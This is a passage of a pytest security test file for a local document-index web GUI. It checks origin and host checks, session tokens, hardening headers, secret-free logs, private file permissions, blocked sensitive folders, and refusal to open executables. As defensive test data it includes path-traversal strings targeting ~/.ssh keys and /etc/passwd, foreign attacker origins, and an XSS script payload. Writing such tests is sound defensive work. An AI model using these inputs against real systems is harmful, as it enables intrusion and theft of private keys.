"""One test group per row of the Security table in docs/plans/m11-local-gui.md.

Rows whose control arrives with a later route are covered where that route lands: connecting a
sensitive folder, the cloud confirm and folder limits (PR B); reading files outside a folder,
opening files, script and prompt injection through the ask route, and keys in answers (PR C, the
last section of this file).
"""

from __future__ import annotations

import logging
import os
import re
import sqlite3
import stat
from collections.abc import Iterator, Sequence
from pathlib import Path
from typing import cast

import pytest
from fastapi.testclient import TestClient
from pydantic import SecretStr
from starlette.types import ASGIApp

from docs_index.answer import LINK_REMOVED, NOT_FOUND
from docs_index.gui import launch as launch_module
from docs_index.gui import security
from docs_index.gui.app import UiConfig, create_app
from docs_index.gui.asking import build_chains
from docs_index.gui.opener import Opener, OpenRefused, resolve_target
from docs_index.gui.paths import ensure_data_dir, env_file_exposed, tighten
from docs_index.gui.registry import Registry
from docs_index.gui.security import RESTART_HINT, cookie_name
from docs_index.llm import Message, ProviderError
from docs_index.settings import Settings
from tests.fake_llm import FakeLLM, reply_json
from tests.gui_support import (
    BASE,
    GEMINI_KEY,
    GROQ_KEY,
    JSON,
    PORT,
    TOKEN,
    chains_of,
    make_client,
    running_gui,
    sign_in,
)
from tests.test_gui_ask import PAGES, QUESTION, Recorder, cors_reply
from tests.test_injection import ATTACK_MARKERS, CANARY, CASES, FIXTURES


@pytest.fixture
def client(tmp_path: Path) -> TestClient:
    return make_client(tmp_path / "data")


@pytest.fixture
def signed_in(client: TestClient) -> TestClient:
    sign_in(client)
    return client


def headers_of(response) -> dict[str, str]:  # type: ignore[no-untyped-def]
    return {k.lower(): v for k, v in response.headers.items()}


# --- Row 1: cross-site request from a page you visit ---


def test_no_cookie_is_401_with_the_restart_hint(client: TestClient) -> None:
    page = client.get("/")
    assert page.status_code == 401
    assert "docs-index ui again" in page.text and "Ctrl+C" in page.text
    api = client.get("/api/settings")
    assert api.status_code == 401
    assert api.json()["message"] == RESTART_HINT
    assert TOKEN not in page.text + api.text


def test_foreign_origin_is_403_even_with_the_cookie(signed_in: TestClient) -> None:
    for origin in (
        "https://evil.example",
        "http://127.0.0.1:9999",
        "http://localhost:8790",
        "null",
    ):
        assert signed_in.get("/api/settings", headers={"origin": origin}).status_code == 403
        post = signed_in.post("/api/x", json={}, headers={"origin": origin})
        assert post.status_code == 403


def test_own_origin_is_accepted(signed_in: TestClient) -> None:
    assert signed_in.get("/api/settings", headers={"origin": BASE}).status_code == 200


def test_cross_site_fetch_metadata_is_403(signed_in: TestClient) -> None:
    for site in ("cross-site", "same-site"):
        assert signed_in.get("/api/settings", headers={"sec-fetch-site": site}).status_code == 403
    assert (
        signed_in.get("/api/settings", headers={"sec-fetch-site": "same-origin"}).status_code == 200
    )


def test_form_post_is_415(signed_in: TestClient) -> None:
    form = signed_in.post("/api/folders", data={"path": "/Users/me/.ssh"})
    assert form.status_code == 415
    plain = signed_in.post("/api/folders", content="{}", headers={"content-type": "text/plain"})
    assert plain.status_code == 415
    for method in ("PATCH", "PUT", "DELETE"):
        assert signed_in.request(method, "/api/folders/x").status_code == 415


def test_json_post_passes_the_gate(signed_in: TestClient) -> None:
    # A route that does not exist: 404/405 from the router proves the gatekeeper let it through.
    assert signed_in.post("/api/no-such-route", json={}).status_code in {404, 405}
    mixed = signed_in.post(
        "/api/no-such-route",
        content="{}",
        headers={"content-type": "Application/JSON; charset=utf-8"},
    )
    assert mixed.status_code in {404, 405}


def test_no_cors_headers_anywhere(client: TestClient) -> None:
    responses = [
        client.get("/"),
        client.get("/api/settings", headers={"origin": "https://evil.example"}),
        client.options(
            "/api/folders",
            headers={"origin": "https://evil.example", "access-control-request-method": "POST"},
        ),
    ]
    sign_in(client)
    responses += [client.get("/api/settings"), client.get("/health"), client.get("/nope")]
    for response in responses:
        assert not [h for h in response.headers if h.lower().startswith("access-control-")]


def test_session_cookie_flags_and_name(client: TestClient) -> None:
    response = client.get(f"/?token={TOKEN}")
    cookie = response.headers["set-cookie"]
    assert cookie.startswith(f"{cookie_name(PORT)}=") and cookie_name(PORT) == "docs_index_8790"
    assert "httponly" in cookie.lower() and "samesite=strict" in cookie.lower()
    assert (
        "max-age" not in cookie.lower() and "expires" not in cookie.lower()
    )  # dies with the browser
    assert TOKEN not in cookie  # the cookie is a different secret from the launch token


def test_cookie_of_another_port_is_not_accepted(tmp_path: Path) -> None:
    other = make_client(tmp_path / "a", port=8791)
    value = sign_in(other, port=8791)
    mine = make_client(tmp_path / "b")
    sign_in(mine)
    mine.cookies.clear()
    assert (
        mine.get("/api/settings", headers={"cookie": f"docs_index_8791={value}"}).status_code == 401
    )
    assert (
        mine.get("/api/settings", headers={"cookie": f"docs_index_8790={value}"}).status_code == 401
    )


# --- Row 2: DNS rebinding ---


@pytest.mark.parametrize(
    "host", ["evil.example:8790", "127.0.0.1", "127.0.0.1:9999", "localhost", "", "[::1]:8790"]
)
def test_wrong_host_is_403(signed_in: TestClient, host: str) -> None:
    assert signed_in.get("/api/history", headers={"host": host}).status_code == 403
    assert signed_in.get("/health", headers={"host": host}).status_code == 403
    assert signed_in.get("/", headers={"host": host}).status_code == 403


def test_localhost_is_redirected_to_127_0_0_1(client: TestClient) -> None:
    response = client.get(f"http://localhost:{PORT}/?token={TOKEN}")
    assert response.status_code == 307
    assert response.headers["location"] == f"{BASE}/?token={TOKEN}"
    again = client.get(f"http://localhost:{PORT}/api/settings")
    assert again.status_code == 307 and again.headers["location"] == f"{BASE}/api/settings"
    assert client.get(f"/?token={TOKEN}").status_code == 303  # the redirect did not use the token
    assert client.post(f"http://localhost:{PORT}/api/folders", json={}).status_code == 403


def test_redirect_cannot_be_pointed_at_another_host(client: TestClient) -> None:
    response = client.get(f"http://localhost:{PORT}//evil.example/x")
    assert response.headers["location"].startswith(f"{BASE}/")


def test_health_passes_the_host_check_and_says_only_ok(client: TestClient) -> None:
    for url in (f"{BASE}/health", f"http://localhost:{PORT}/health"):
        response = client.get(url)
        assert response.status_code == 200 and response.text == "ok"
        assert response.headers["content-type"].startswith("text/plain")
    assert client.get("/health", headers={"origin": "https://evil.example"}).status_code == 403
    assert client.post("/health", json={}).status_code == 401  # only GET is the health check


# --- Row 3: another program on the Mac ---


def test_token_works_once(client: TestClient, tmp_path: Path) -> None:
    assert client.get(f"/?token={TOKEN}").status_code == 303
    stranger = TestClient(client.app, base_url=BASE, follow_redirects=False)
    replay = stranger.get(f"/?token={TOKEN}")
    assert replay.status_code == 401 and "set-cookie" not in replay.headers
    assert stranger.get("/api/settings").status_code == 401


def test_wrong_and_malformed_tokens_are_refused(client: TestClient) -> None:
    for query in (
        "token=nope",
        "token=",
        "token",
        f"token={TOKEN}&token={TOKEN}",
        f"token={TOKEN}x",
    ):
        response = client.get(f"/?{query}")
        assert response.status_code == 401, query
    assert client.get(f"/?token={TOKEN}").status_code == 303  # none of them used it up


def test_token_is_only_exchanged_at_the_root(client: TestClient) -> None:
    assert client.get(f"/api/settings?token={TOKEN}").status_code == 401
    assert client.get(f"/app.js?token={TOKEN}").status_code == 401
    assert client.post(f"/?token={TOKEN}", json={}).status_code == 401
    assert client.get(f"/?token={TOKEN}").status_code == 303


def test_signed_in_browser_reopening_the_used_link_just_goes_home(signed_in: TestClient) -> None:
    response = signed_in.get(f"/?token={TOKEN}")
    assert response.status_code == 303 and response.headers["location"] == "/"
    assert "set-cookie" not in response.headers


def test_a_forged_session_value_is_refused(signed_in: TestClient) -> None:
    signed_in.cookies.clear()
    forged = {"cookie": f"{cookie_name(PORT)}=guess"}
    assert signed_in.get("/api/settings", headers=forged).status_code == 401


def test_secrets_are_compared_in_constant_time(
    client: TestClient, monkeypatch: pytest.MonkeyPatch
) -> None:
    calls: list[int] = []
    real = security.hmac.compare_digest

    def spy(a: bytes, b: bytes) -> bool:
        calls.append(1)
        return real(a, b)

    monkeypatch.setattr(security.hmac, "compare_digest", spy)
    sign_in(client)
    client.get("/api/settings")
    assert len(calls) >= 2  # the token, then the session cookie


def test_the_server_listens_on_loopback_only(tmp_path: Path) -> None:
    from docs_index.gui.launch import prepare

    launch = prepare(0, tmp_path / "data")
    try:
        assert launch.sock.getsockname()[0] == "127.0.0.1"
        assert launch.launch_url.startswith(f"http://127.0.0.1:{launch.port}/?token=")
    finally:
        launch.sock.close()


# --- Row 7: script injected through document text (the parts that exist in PR A) ---


def test_csp_and_hardening_headers_on_every_response(client: TestClient) -> None:
    sign_in(client)
    big = client.post("/api/x", content=b"x" * 70_000, headers={"content-type": "application/json"})
    responses = [
        client.get("/"), client.get("/app.js"), client.get("/styles.css"),
        client.get("/api/settings"), client.get("/health"), client.get("/nope"),
        big, client.post("/api/x", data={"a": "b"}),
        client.get("/", headers={"host": "evil.example"}),
        client.get("/api/settings", headers={"origin": "https://evil.example"}),
        TestClient(client.app, base_url=BASE).get("/"),  # a 401
    ]  # fmt: skip
    assert big.status_code == 413
    for response in responses:
        h = headers_of(response)
        csp = h["content-security-policy"]
        assert "default-src 'self'" in csp and "frame-ancestors 'none'" in csp
        assert "unsafe-inline" not in csp and "unsafe-eval" not in csp
        assert h["x-content-type-options"] == "nosniff"
        assert h["referrer-policy"] == "no-referrer"
        assert h["cache-control"] == "no-store"


def test_page_has_no_inline_script_or_handlers_and_js_never_writes_html() -> None:
    import re

    static = Path(security.__file__).parent / "static"
    html = (static / "index.html").read_text()
    js = (static / "app.js").read_text()
    assert not re.search(r"<script(?![^>]*\bsrc=)", html)
    assert not re.search(r"\son\w+\s*=", html) and "style=" not in html and "<style" not in html
    for banned in (
        "innerHTML",
        "outerHTML",
        "insertAdjacentHTML",
        "document.write",
        "eval(",
        "new Function",
    ):
        assert banned not in js, banned
    assert sum(len(p.read_bytes()) for p in static.iterdir()) < 60_000


# --- Row 11: leaking keys or history ---


def test_settings_never_returns_key_values(signed_in: TestClient) -> None:
    response = signed_in.get("/api/settings")
    assert response.status_code == 200
    body = response.json()
    assert body["keys"] == {"gemini": True, "groq": True}
    assert GEMINI_KEY not in response.text and GROQ_KEY not in response.text
    assert set(body) == {"version", "data_dir", "keys", "models"}


def test_blank_keys_count_as_not_configured(tmp_path: Path) -> None:
    from pydantic import SecretStr

    from docs_index.gui.app import UiConfig, create_app
    from docs_index.gui.paths import ensure_data_dir
    from docs_index.settings import Settings

    root = ensure_data_dir(tmp_path / "d")
    settings = Settings(_env_file=None, gemini_api_key=SecretStr("  "))  # type: ignore[call-arg]  # pyright: ignore[reportCallIssue]
    client = TestClient(create_app(UiConfig(root, PORT, TOKEN, settings)), base_url=BASE)
    client.get(f"/?token={TOKEN}", follow_redirects=False)
    assert client.get("/api/settings").json()["keys"] == {"gemini": False, "groq": False}


def test_logs_never_hold_keys_token_or_session(
    client: TestClient, caplog: pytest.LogCaptureFixture
) -> None:
    caplog.set_level(logging.DEBUG)
    session = sign_in(client)
    client.get("/api/settings")
    client.get("/", headers={"host": "evil.example"})
    client.get(f"/?token={TOKEN}x")
    client.get("/health")
    ours = [r for r in caplog.records if r.name.startswith("docs_index")]  # not the test client's
    assert {"session_started", "request_refused", "http_request"} <= {r.getMessage() for r in ours}
    text = " ".join(f"{r.getMessage()} {vars(r)}" for r in ours)
    for secret in (GEMINI_KEY, GROQ_KEY, TOKEN, session):
        assert secret not in text


def test_data_folder_and_files_are_private(signed_in: TestClient, tmp_path: Path) -> None:
    root = tmp_path / "data"
    registry = Registry.open(root / "app.db")  # a second connection writing, as the app will
    with registry._db:  # pyright: ignore[reportPrivateUsage]
        registry._db.execute("INSERT INTO settings VALUES ('a', 'b')")  # pyright: ignore[reportPrivateUsage]
    registry.close()
    tighten(root)
    seen = [root, *root.rglob("*")]
    assert {p.name for p in seen} >= {"data", "indexes", "models", "app.db"}
    for path in seen:
        mode = stat.S_IMODE(path.stat().st_mode)
        assert mode == (0o700 if path.is_dir() else 0o600), f"{path}: {oct(mode)}"


def test_wal_files_are_born_private(tmp_path: Path) -> None:
    previous = os.umask(0o022)  # a permissive umask must not matter
    try:
        registry = Registry.open(tmp_path / "app.db")
        registry._db.execute("INSERT INTO settings VALUES ('a', 'b')")  # pyright: ignore[reportPrivateUsage]
        registry._db.commit()  # pyright: ignore[reportPrivateUsage]
        for path in tmp_path.iterdir():
            assert stat.S_IMODE(path.stat().st_mode) == 0o600, path
        registry.close()
    finally:
        os.umask(previous)


# =========================================================================================
# PR B rows: sensitive folders, data sent to the cloud, exhausting the Mac, leaking history
# =========================================================================================


def _mkdir(path: Path) -> Path:
    path.mkdir(parents=True, exist_ok=True)
    return path


@pytest.fixture
def gui(tmp_path: Path):  # type: ignore[no-untyped-def]
    from tests.gui_support import running_gui

    with running_gui(tmp_path) as running:
        yield running


def refused(gui, path: str | Path) -> str:  # type: ignore[no-untyped-def]
    """The reason both the preview and the connect call give; nothing may be registered."""
    check = gui.client.post("/api/folders/check", json={"path": str(path)}).json()
    assert check["ok"] is False and check["reason"], path
    connect = gui.connect(path)
    assert connect.status_code == 400, (path, connect.text)
    assert connect.json()["message"] == check["reason"]
    assert gui.items() == []
    return str(check["reason"])


def test_blocked_folders_are_refused_with_their_reason(gui) -> None:  # type: ignore[no-untyped-def]
    home = gui.home
    _mkdir(home / ".ssh")
    _mkdir(home / "Library" / "Application Support")
    _mkdir(home / "Library" / "Mobile Documents" / "com~apple~Notes")
    _mkdir(home / "Documents" / ".git")
    cases = {
        "/": "whole disk",
        str(home): "home folder",
        str(home / ".ssh"): "hidden",
        str(home / "Documents" / ".git"): "hidden",
        str(home / "Library"): "Library",
        str(home / "Library" / "Application Support"): "Library",
        str(home / "Library" / "Mobile Documents"): "Library",
        str(home / "Library" / "Mobile Documents" / "com~apple~Notes"): "Library",
        "~": "home folder",
        "~/.ssh": "hidden",
        "/etc": "system folder",
        "/usr": "system folder",
        "/var": "system folder",
    }
    for system in ("/System", "/private/etc", "/Library", "/Applications", "/proc"):
        if Path(system).is_dir():
            cases[system] = "system folder"
    for path, expect in cases.items():
        assert expect in refused(gui, path), path


def test_bad_paths_are_refused(gui) -> None:  # type: ignore[no-untyped-def]
    (gui.home / "file.md").write_text("x", "utf-8")
    for path, expect in {
        "": "enter a folder path",
        "relative/dir": "full path",
        "../etc": "full path",
        str(gui.home / "missing"): "does not exist",
        str(gui.home / "file.md"): "file, not a folder",
        "x\x00y": "enter a folder path",
    }.items():
        assert expect in refused(gui, path), path


def test_symlinks_to_blocked_places_are_resolved_before_the_check(gui) -> None:  # type: ignore[no-untyped-def]
    (gui.home / "Documents").mkdir(parents=True)
    ssh = _mkdir(gui.home / ".ssh")
    (gui.home / "Documents" / "innocent").symlink_to(ssh)
    (gui.home / "Documents" / "etc-link").symlink_to("/etc")
    (gui.home / "Documents" / "home-link").symlink_to(gui.home)
    assert "hidden" in refused(gui, gui.home / "Documents" / "innocent")
    assert "system folder" in refused(gui, gui.home / "Documents" / "etc-link")
    assert "home folder" in refused(gui, gui.home / "Documents" / "home-link")


def test_the_apps_own_data_folder_is_refused(gui) -> None:  # type: ignore[no-untyped-def]
    assert "own data" in refused(gui, gui.data)
    assert "own data" in refused(gui, gui.data / "indexes")
    assert "own data" in refused(gui, gui.tmp)  # a folder that contains the data folder


def test_icloud_drive_and_cloudstorage_are_allowed_but_the_rest_of_library_is_not(gui) -> None:  # type: ignore[no-untyped-def]
    home = gui.home
    icloud = _mkdir(home / "Library" / "Mobile Documents" / "com~apple~CloudDocs" / "Notes")
    (icloud / "a.md").write_text("# A\n\ntext", "utf-8")
    dropbox = _mkdir(home / "Library" / "CloudStorage" / "Dropbox" / "Work")
    drive = _mkdir(home / "Library" / "CloudStorage" / "GoogleDrive-me@example.com" / "My Drive")
    (dropbox / "b.md").write_text("# B\n\ntext", "utf-8")
    top = home / "Library" / "Mobile Documents" / "com~apple~CloudDocs"
    for path in (icloud, top, dropbox, drive, home / "Library" / "CloudStorage"):
        check = gui.client.post("/api/folders/check", json={"path": str(path)}).json()
        assert check["ok"], (path, check["reason"])
    assert gui.connect_ready(icloud, "iCloud notes")["documents"] == 1
    assert gui.connect_ready(dropbox, "Dropbox work")["documents"] == 1
    # Look-alikes stay blocked: a sibling container, and a name that only starts the same way.
    _mkdir(home / "Library" / "CloudStorageX")
    _mkdir(home / "Library" / "Mobile Documents" / "com~apple~CloudDocsX")
    for path in (
        home / "Library" / "CloudStorageX",
        home / "Library" / "Mobile Documents" / "com~apple~CloudDocsX",
    ):
        assert gui.client.post("/api/folders/check", json={"path": str(path)}).json()["ok"] is False


def test_browse_marks_library_blocked_and_lets_you_walk_into_the_cloud_folders(gui) -> None:  # type: ignore[no-untyped-def]
    home = gui.home
    _mkdir(home / "Library" / "CloudStorage" / "Dropbox")
    _mkdir(home / "Library" / "Caches")
    _mkdir(home / "Documents" / "notes")
    (home / "Documents" / "readme.md").write_text("x", "utf-8")
    _mkdir(home / ".hidden")
    top = gui.client.get("/api/browse").json()
    names = {e["name"]: e for e in top["entries"]}
    assert top["path"] == str(home.resolve()) and set(names) == {
        "Documents",
        "Library",
    }  # no files, no hidden
    assert names["Library"]["blocked"] and "Library" in names["Library"]["reason"]
    assert not names["Documents"]["blocked"]
    library = gui.client.get("/api/browse", params={"path": names["Library"]["path"]}).json()
    assert {e["name"]: e["blocked"] for e in library["entries"]} == {
        "CloudStorage": False,
        "Caches": True,
    }
    storage = gui.client.get(
        "/api/browse", params={"path": str(home / "Library" / "CloudStorage")}
    ).json()
    assert [(e["name"], e["blocked"]) for e in storage["entries"]] == [("Dropbox", False)]
    assert storage["parent"] == str(home.resolve() / "Library")
    assert [c["name"] for c in storage["breadcrumbs"]][-2:] == ["Library", "CloudStorage"]
    assert gui.client.get("/api/browse", params={"path": "relative"}).status_code == 400
    assert gui.client.get("/api/browse", params={"path": str(home / "nope")}).status_code == 400
    assert gui.client.get("/api/browse", params={"path": "~"}).json()["path"] == str(
        home.resolve()
    )  # ~ is the app's home


def test_overlapping_folders_are_refused(gui) -> None:  # type: ignore[no-untyped-def]
    parent = gui.folder("projects", {"readme.md": "# Hi\n\ntext"})
    child = _mkdir(parent / "web")
    sibling = gui.folder("other", 1)
    gui.connect_ready(parent, "Projects")
    assert "already connected as “Projects”" in refused_keep(gui, parent)
    assert "inside “Projects”" in refused_keep(gui, child)
    assert "contains “Projects”" in refused_keep(gui, parent.parent)
    assert gui.client.post("/api/folders/check", json={"path": str(sibling)}).json()["ok"]


def refused_keep(gui, path: Path) -> str:  # type: ignore[no-untyped-def]
    """Like ``refused`` but other folders may already be connected."""
    check = gui.client.post("/api/folders/check", json={"path": str(path)}).json()
    assert check["ok"] is False
    before = len(gui.items())
    connect = gui.connect(path)
    assert connect.status_code == 400 and connect.json()["message"] == check["reason"]
    assert len(gui.items()) == before
    return str(check["reason"])


@pytest.mark.skipif(os.name == "nt" or os.getuid() == 0, reason="needs a normal user")
def test_a_folder_the_user_cannot_read_says_how_to_allow_it(gui) -> None:  # type: ignore[no-untyped-def]
    locked = gui.folder("locked", 1)
    locked.chmod(0)
    try:
        assert "System Settings" in refused(gui, locked)
    finally:
        locked.chmod(0o700)


# -- data sent to the cloud --------------------------------------------------------------


def test_connecting_without_the_cloud_acknowledgement_is_refused(gui) -> None:  # type: ignore[no-untyped-def]
    path = gui.folder("notes", 2)
    for body in ({"path": str(path)}, {"path": str(path), "cloud_ack": False}):
        response = gui.client.post("/api/folders", json=body)
        assert response.status_code == 400 and "cloud notice" in response.json()["message"]
    assert gui.items() == [] and gui.index_files() == []  # not even an index was created
    registry = Registry.open(gui.data / "app.db")
    assert registry.folders() == []
    registry.close()


def test_the_acknowledgement_is_stored_with_its_date(gui) -> None:  # type: ignore[no-untyped-def]
    from datetime import UTC, datetime, timedelta

    item = gui.connect_ready(gui.folder("notes", 1))
    stamp = datetime.fromisoformat(item["cloud_ack_at"])
    assert abs(datetime.now(UTC) - stamp) < timedelta(minutes=2)
    registry = Registry.open(gui.data / "app.db")
    assert registry.folders()[0].cloud_ack_at == item["cloud_ack_at"]
    registry.close()


# -- exhausting the Mac ------------------------------------------------------------------


def test_folder_and_file_limits_are_refused_with_a_clear_message(tmp_path: Path) -> None:
    from docs_index.gui.workspace import Limits
    from tests.gui_support import running_gui

    with running_gui(tmp_path, limits=Limits(max_folders=2, max_files=5)) as gui:
        assert gui.connect_ready(gui.folder("one", 1))["documents"] == 1
        assert gui.connect_ready(gui.folder("two", 1))["documents"] == 1
        third = gui.folder("three", 1)
        message = gui.connect(third).json()["message"]
        assert "at most 2 folders" in message
        assert len(gui.items()) == 2
        check = gui.client.post("/api/folders/check", json={"path": str(third)}).json()
        assert check["ok"] is False and "at most 2 folders" in check["reason"]
    (tmp_path / "second").mkdir()
    with running_gui(tmp_path / "second", limits=Limits(max_folders=5, max_files=5)) as gui:
        crowded = gui.folder("crowded", 6)
        reason = refused(gui, crowded)
        assert "more than 5 supported files" in reason and "smaller folder" in reason


def test_the_default_limits_are_the_plans(gui) -> None:  # type: ignore[no-untyped-def]
    from docs_index.gui import paths

    assert paths.MAX_FOLDERS == 10 and paths.MAX_FILES == 20_000
    assert gui.client.get("/api/folders").json()["limits"] == {"folders": 10, "files": 20000}


def test_a_huge_walk_gives_up_instead_of_scanning_forever(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from docs_index.gui import paths
    from tests.gui_support import running_gui

    monkeypatch.setattr(paths, "PREVIEW_ENTRY_CAP", 10)
    with running_gui(tmp_path) as gui:
        busy = gui.folder("busy", {f"p{n}.txt": "x" for n in range(30)})
        assert "too many files to scan" in refused(gui, busy)


# -- leaking history: the new files ------------------------------------------------------


def test_index_and_cache_files_are_private_even_with_a_permissive_umask(tmp_path: Path) -> None:
    from tests.gui_support import running_gui

    previous = os.umask(0o022)
    try:
        with running_gui(tmp_path) as gui:
            item = gui.connect_ready(gui.folder("notes", 3))
            (gui.home / "Documents" / "notes" / "more.md").write_text("# More\n\ntext", "utf-8")
            wait = __import__("tests.gui_support", fromlist=["wait_until"]).wait_until
            wait("more", lambda: gui.item(item["id"])["documents"] == 4)
            files = [p for p in gui.index_files() if p.name.startswith(item["id"])]
            names = {p.name for p in files}
            assert {f"{item['id']}.db", f"{item['id']}.cache.db"} <= names
            for path in [
                gui.data,
                gui.data / "indexes",
                gui.data / "models",
                *files,
                gui.data / "app.db",
            ]:
                mode = stat.S_IMODE(path.stat().st_mode)
                assert mode == (0o700 if path.is_dir() else 0o600), f"{path.name}: {oct(mode)}"
    finally:
        os.umask(previous)


def test_folder_responses_and_logs_never_hold_keys(gui, caplog: pytest.LogCaptureFixture) -> None:  # type: ignore[no-untyped-def]
    caplog.set_level(logging.DEBUG)
    item = gui.connect_ready(gui.folder("notes", 2))
    body = (
        gui.client.get("/api/folders").text
        + gui.client.get(f"/api/folders/{item['id']}/failed").text
    )
    body += (
        gui.client.get("/api/browse").text
        + gui.client.post("/api/folders/check", json={"path": "/etc"}).text
    )
    ours = " ".join(
        f"{r.getMessage()} {vars(r)}" for r in caplog.records if r.name.startswith("docs_index")
    )
    for secret in (GEMINI_KEY, GROQ_KEY, TOKEN):
        assert secret not in body and secret not in ours


# -- the shipped app still refuses system folders ----------------------------------------


def test_the_production_app_refuses_private_and_the_test_hook_is_not_reachable(
    tmp_path: Path,
) -> None:
    """``system_exempt`` exists only in ``UiConfig``; `docs-index ui` builds the app without it."""
    import argparse

    from docs_index import cli
    from docs_index.gui.launch import prepare

    launch = prepare(0, tmp_path / "data")
    try:
        app = cast(ASGIApp, launch.server.config.app)
        client = TestClient(app, base_url=f"http://127.0.0.1:{launch.port}", follow_redirects=False)
        assert client.get(launch.launch_url.split(f":{launch.port}", 1)[1]).status_code == 303
        probes = [
            Path("/etc"),
            Path("/private/etc"),
            Path("/private/var"),
            Path("/private/tmp"),
            tmp_path.resolve(),
        ]
        if str(tmp_path.resolve()).startswith("/private/"):  # macOS: pytest's own tmp folders
            probes.append(tmp_path.resolve() / "data")
        for probe in probes:
            if not probe.exists():
                continue
            reply = client.post("/api/folders/check", json={"path": str(probe)}).json()
            assert reply["ok"] is False, probe
        macos_tmp = tmp_path.resolve()
        if str(macos_tmp).startswith("/private/"):
            plain = macos_tmp / "notes"
            plain.mkdir()
            reply = client.post("/api/folders/check", json={"path": str(plain)}).json()
            assert reply["ok"] is False and "/private is a system folder" in reply["reason"]
    finally:
        launch.sock.close()
    ui = next(
        action
        for action in cli.build_parser()._actions
        if isinstance(action, argparse._SubParsersAction)  # pyright: ignore[reportPrivateUsage]
    ).choices["ui"]
    flags = {flag for action in ui._actions for flag in action.option_strings}  # pyright: ignore[reportPrivateUsage]
    assert flags == {"-h", "--help", "--port", "--no-browser", "--data-dir"}


def test_nothing_reads_the_environment_to_relax_the_folder_rules() -> None:
    import inspect
    import re

    from docs_index.gui import app, launch, paths, workspace

    for module in (paths, workspace, app, launch):
        source = inspect.getsource(module)
        assert not re.search(r"os\.environ|getenv|environ\[|environ\.", source), module.__name__


# =========================================================================================
# PR C rows: reading outside a folder, opening runs code, script and prompt injection, keys
# =========================================================================================


def first_chunk_id(messages: Sequence[Message]) -> str:
    match = re.search(r'<chunk id="([0-9a-f]+)"', messages[-1].content)
    assert match
    return match[1]


@pytest.fixture
def asking(tmp_path: Path):  # type: ignore[no-untyped-def]
    """A running app with a scripted model and a recording opener, one folder connected."""
    llm, recorder = FakeLLM(cors_reply), Recorder()
    with running_gui(
        tmp_path, chains_factory=chains_of(llm), opener=Opener(recorder, "darwin")
    ) as running:
        item = running.connect_ready(running.folder("notes", dict(PAGES)))
        yield running, item["id"], llm, recorder


# --- Row 4: reading files outside a folder ---


def test_source_cannot_read_outside_the_folder(asking, tmp_path: Path) -> None:  # type: ignore[no-untyped-def]
    gui, folder, _, _ = asking
    (gui.home / ".ssh").mkdir()
    (gui.home / ".ssh" / "id_ed25519").write_text(f"PRIVATE-KEY {CANARY}")
    (tmp_path / "outside.md").write_text(f"# Out\n\n{CANARY}\n")
    attempts = [
        "../../.ssh/id_ed25519",
        "../../../.ssh/id_ed25519",
        "..%2f..%2f.ssh%2fid_ed25519",
        "/etc/passwd",
        str(gui.home / ".ssh" / "id_ed25519"),
        "..\\..\\.ssh\\id_ed25519",
        "sub/../../outside.md",
        "~/.ssh/id_ed25519",
        "",
    ]
    for attempt in attempts:
        reply = gui.client.get(
            "/api/source", params={"folder": folder, "file": attempt, "location": "x"}
        )
        assert reply.status_code in (400, 422), attempt
        assert CANARY not in reply.text and "PRIVATE-KEY" not in reply.text, attempt
    raw = gui.client.get(f"/api/source?folder={folder}&file=..%2f..%2f.ssh%2fid_ed25519&location=x")
    assert raw.status_code == 400 and CANARY not in raw.text


def test_source_refuses_a_symlink_that_now_points_out_of_the_folder(asking, tmp_path: Path) -> None:  # type: ignore[no-untyped-def]
    gui, folder, _, _ = asking
    gui.client.patch(f"/api/folders/{folder}", json={"paused": True})  # the index stays as it is
    secret = tmp_path / "outside.md"
    secret.write_text(f"# CORS\n\n{CANARY}\n")
    notes = gui.home / "Documents" / "notes"
    (notes / "cors.md").unlink()
    (notes / "cors.md").symlink_to(secret)  # indexed as cors.md; on disk it leads outside
    reply = gui.client.get(
        "/api/source", params={"folder": folder, "file": "cors.md", "location": "CORS"}
    )
    assert reply.status_code == 400 and "outside" in reply.json()["message"]
    assert CANARY not in reply.text
    assert str(tmp_path) not in reply.text


def test_a_symlink_leaving_the_folder_is_never_indexed(asking, tmp_path: Path) -> None:  # type: ignore[no-untyped-def]
    gui, folder, _, _ = asking
    secret = tmp_path / "secret.md"
    secret.write_text(f"# Secret\n\n{CANARY}\n")
    (gui.home / "Documents" / "notes" / "link.md").symlink_to(secret)
    gui.client.post(f"/api/folders/{folder}/reindex", headers=JSON)
    gui.wait_status(folder, "watching", "ready")
    reply = gui.client.get(
        "/api/source", params={"folder": folder, "file": "link.md", "location": "Secret"}
    )
    assert reply.status_code == 400 and CANARY not in reply.text
    answer = gui.client.post("/api/ask", json={"question": CANARY, "scope": folder})
    assert CANARY not in answer.text.replace(f'"question": "{CANARY}"', "").replace(
        f'"question":"{CANARY}"', ""
    )


# --- Row 6: opening runs code ---


@pytest.mark.parametrize(
    "name",
    [
        "install.command",
        "run.sh",
        "tool.app",
        "x.py",
        "x.pkg",
        "x.dmg",
        "x.html",
        "x.webloc",
        "x.terminal",
        "x",
        "x.md.command",
    ],
)
def test_only_document_types_open_and_a_link_is_judged_by_its_target(
    tmp_path: Path, name: str
) -> None:
    root = tmp_path / "root"
    root.mkdir()
    (root / name).write_text("#!/bin/sh\necho hi\n")
    with pytest.raises(OpenRefused):
        resolve_target(root, name)
    (root / "notes.md").symlink_to(root / name)  # a friendly name in front of it changes nothing
    with pytest.raises(OpenRefused):
        resolve_target(root, "notes.md")


def test_open_is_refused_for_paths_the_index_does_not_hold(asking) -> None:  # type: ignore[no-untyped-def]
    gui, folder, _, recorder = asking
    (gui.home / "Documents" / "notes" / "install.command").write_text("#!/bin/sh\necho hi\n")
    for name in (
        "install.command",
        "../notes/cors.md/../../../etc/hosts",
        "/Applications/Safari.app",
    ):
        reply = gui.client.post("/api/open", json={"folder": folder, "file": name})
        assert reply.status_code == 400, name
    assert recorder.commands == []  # `open` was never called


def test_open_is_never_called_through_a_shell(monkeypatch: pytest.MonkeyPatch) -> None:
    import inspect

    from docs_index.gui import opener

    source = inspect.getsource(opener)
    assert "shell=True" not in source and "os.system" not in source and "Popen" not in source
    assert "subprocess.run(" in source


# --- Row 7: script injected through document text ---

SCRIPT = "<script>alert('pwned')</script><img src=x onerror=alert(2)>"


def test_script_in_a_document_and_in_an_answer_stays_text(tmp_path: Path) -> None:
    sentence = (
        f"Allow a browser app on another origin to call the API {SCRIPT} by adding CORSMiddleware."
    )

    def reply(messages: Sequence[Message]) -> str:
        chunk = first_chunk_id(messages)
        return reply_json(True, f"Answer with {SCRIPT}", [chunk], [(chunk, sentence)])

